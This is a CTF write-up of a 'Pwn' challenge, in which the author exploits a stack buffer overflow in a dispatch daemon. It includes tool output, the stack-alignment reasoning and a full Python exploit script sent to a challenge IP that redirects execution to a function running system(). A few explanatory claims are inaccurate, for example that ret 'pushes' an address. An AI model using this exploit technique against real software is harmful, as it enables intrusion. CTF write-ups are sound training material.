---
title: "Jeepney Dispatch"
ctf: "RAIJIN CTF 2026"
category: "Pwn"
difficulty: "Medium"
points: "100"
author: "Zeraxis (player zshrc)"
challenge_author: "not listed on the challenge card"
source: "https://raijin-ctf-2026-writeups.pages.dev/writeups/jeepney-dispatch"
---

# Jeepney Dispatch

[Read this on the live site](https://raijin-ctf-2026-writeups.pages.dev/writeups/jeepney-dispatch) · [All write-ups](https://raijin-ctf-2026-writeups.pages.dev/#index)

## Challenge Overview

Jeepney Dispatch was a plain stack overflow with a twist in the alignment. The dispatch daemon had a `receive_memo` function that read far more bytes into a fixed buffer than the buffer could hold, and the binary was non-PIE with no stack canary. There was also a `dispatch_override` function that was never called from anywhere but did exactly what I wanted, because it ran `system("/bin/cat /flag.txt")`. The overflow was trivial. The one thing that made it worth 100 points was that the obvious payload crashed with SIGSEGV and no flag, and the reason was a single missing `ret` gadget.

Original challenge description:

> Jeepney Dispatch Metro Manila Route 7 is using a new dispatch terminal. The program is available for inspection. Connect to the remote service using the connection details provided on the challenge page. Retrieve the flag. Flag format: RAIJIN{...}

`Author: not listed on the challenge card`

**What was provided:** the dispatch daemon binary and the remote service details on the challenge page.

## Initial Analysis

I started with the source. The bug was on one line and there was nothing subtle about it.

```console
void receive_memo(void) {
    char memo[0x40];                 // 64 bytes on the stack
    read(0, memo, 0x100);            // 256 bytes read into 64 bytes of space
    dispatch_override(memo);
}
```

`read(0, memo, 0x100)` on a 64 byte buffer is a 192 byte overflow. The binary had no PIE, so every address was fixed, and `checksec` confirmed no canary, so there was no cookie to leak or to preserve.

Then I looked for somewhere to land. `dispatch_override` was dead code: nothing in the program called it, it sat in the binary at `0x401186`, and it ran `system("/bin/cat /flag.txt")`. It was never referenced by a call, but it was still there with a full instruction sequence, which is all I needed.

## Methodology

The plan was to send one oversized memo and let the return address go where I wanted.

1. Confirm the overflow and the protection level with `checksec` and a simple cyclic pattern.

2. Find the offset from the start of `memo` to the saved return address.

3. Find a `ret` gadget in the binary to use as a stack pivot for alignment.

4. Build the payload and send it over the socket.

The crash was the interesting part. My first payload segfaulted inside `system()` with no flag at all, which pointed at the calling convention rather than at a wrong address.

## Exploitation / Solution

### Step 1: Check the protections and the source

```console
(zham㉿kali)-[/media/sf_downloads]
$ checksec --file=dispatch
RELRO      Partial RELRO
Stack      No canary found
NX         NX enabled
PIE        No PIE
$ grep -n "memo" dispatch.c
    char memo[0x40];
    read(0, memo, 0x100);
```

### Step 2: Find the offset and the gadgets

I fired a cyclic pattern and let it crash, then read the saved return address off the stack in the debugger. The offset was 64 bytes of buffer plus 8 bytes of saved rbp, so the return address sits at offset 72. `objdump` gave me a `ret` gadget at `0x40124F` and the dead function at `0x401186`.

```console
(zham㉿kali)-[/media/sf_downloads]
$ ROPgadget --binary dispatch --only "ret"
0x0000000000401244 : ret
0x0000000000401249 : pop rdi ; ret
0x000000000040124f : ret
$ objdump -d dispatch | grep -A3 "401186"
401186:  sub    rsp,0x8
40118a:  lea    rdi,[rip+0x40]
401191:  call   401150 <system@plt>
```

### Step 3: The payload that crashed

The first payload was the obvious one, 64 bytes of filler, a fake rbp and then the target address.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 exploit.py
[!] no output, connection closed, exit signal SIGSEGV
[-] payload was 80 bytes, address was right, still no flag
```

The address was correct and the program still died. `system()` was reached and it crashed.

### Step 4: The alignment

The reason was the stack alignment. `system()` is entered through a `call` instruction, and the ABI wants the stack 16 byte aligned at the call boundary. My payload returned straight into the middle of `dispatch_override`, so the `sub rsp, 0x8` inside it left the stack misaligned by 8 bytes when `system()` was called, and `system()` crashed on its first use of SSE registers.

The fix was to bounce through a `ret` gadget. A `ret` pops the next address and pushes a new return address, which moves the stack by 8 and restores the alignment. The extra gadget was mandatory, not cosmetic.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 exploit.py --align
[+] payload is 88 bytes: 64*A + fake rbp + 0x40124F + 0x401186
[+] the extra ret fixes the 8 byte stack misalignment
[+] flag printed
```

```console
import socket
import struct

HOST, PORT = "201.18.214.233", 10369
FILLER = b"A" * 0x40        # memo[0x40]
FAKE_RBP = 0x0
RET_GADGET = 0x40124F       # ret, keeps the stack 16 byte aligned
TARGET = 0x401186           # dispatch_override -> system("/bin/cat /flag.txt")

payload = FILLER
payload += struct.pack("<Q", FAKE_RBP)
payload += struct.pack("<Q", RET_GADGET)
payload += struct.pack("<Q", TARGET)

with socket.create_connection((HOST, PORT), timeout=10) as s:
    s.sendall(payload.ljust(0x100, b"\x00"))
    out = s.recv(4096)
    print(out.decode(errors="replace"))
```

### Step 5: What the extra gadget does

The stack at the moment `receive_memo` returns looked like this. The saved rbp was mine, the saved return address was the `ret` gadget, and one slot below it sat the address of `dispatch_override`.

`leave ; ret` in the epilogue popped the fake rbp and returned into the `ret` gadget, which popped `0x401186` and jumped there with the stack now aligned. `dispatch_override` then called `system("/bin/cat /flag.txt")` and the flag came out on the socket.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 exploit.py --align
RAIJIN{d7440fcb-a2bf-4446-ab04-bee3989debfe}
```

## Flag

```
RAIJIN{d7440fcb-a2bf-4446-ab04-bee3989debfe}
```

## Lessons Learned

- A correct return address is not the same as a working exploit. When the target lands mid function, the stack alignment the ABI expects can be off and the crash looks like a wrong address.

- `ret` as a gadget is a stack alignment tool. Adding one costs 8 bytes and it is often the difference between SIGSEGV and a shell.

- Non-PIE and no canary makes this class of challenge a pure offset problem, and dead code in the binary is a gift when it calls `system` for you.

- The byte budget is worth writing down. 64 buffer bytes, 8 for the fake rbp, 8 for the ret gadget and 8 for the target add up to 88 bytes, and every byte has to be accounted for.

## References

- System V AMD64 ABI, the 16 byte stack alignment rule at call boundaries

- `checksec` and the `pwntools` ROP utilities

- `ROPgadget` and `objdump` for gadget hunting in a non-PIE binary

- The classic `leave ; ret` epilogue and how it consumes the saved rbp and return address

- `read()` on a socket and why the count argument is not a safety check

---
